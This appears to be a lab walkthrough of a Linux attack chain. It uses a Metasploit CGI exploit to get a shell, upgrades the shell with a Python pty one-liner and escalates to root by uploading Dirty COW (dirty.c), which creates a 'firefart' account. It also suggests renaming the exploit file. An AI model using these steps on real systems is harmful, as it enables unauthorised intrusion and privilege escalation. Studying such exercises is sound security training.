# Step-by-Step

**Start metasploit:** `msfconsole`

**Set Exploit:** `use exploit/path/to/exploit`

**Show available options:** `options`

**You must set RHOSTS:** `set RHOSTS 10.0.5.23`

**Set TARGETURI** (this is how you want to exploit): `set TARGETURI /cgi-bin/status`

**Set your local port:** `set LPORT 443`

**Now exploit 😈:** `exploit` 

<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/772f9985-2abe-47b8-8577-abbdf04a185d" />

- Open shell: `shell`

**IF YOU CANNOT SEE THE SHELL RUN THIS COMMAND:** `python -c 'import pty; pty.spawn("/bin/bash")'`

Run `uname -a` to see what Linux kernel version is running.

<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/2328e34a-55d6-4714-8a2e-8149376f17a7" />

Now we can find the exploit to use:

<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/158d4622-3564-45b2-8311-31b3525ceb30" />

Now upload the file within metasploit:

<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/7a840d37-1a01-4c49-adcb-d401ebe998d5" />

Now enter back into `shell` and `cd /tmp` and you should see the dirty.c file (unless you change the name which I highly recommend).

Run the commands below to setup the exploit:

- It will ask you to create a new password for the account.
<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/28f69630-cee6-4891-8f43-5a5aed14870f" />

- Once you ran the commands you can `su firefart` (the new account it created) and you should have root priveleges.
<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/d68d5430-dd51-4fc8-94f7-a33017aa799e" />
<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/7340006b-c0b0-4a1e-ace8-f868a9d3c46a" />

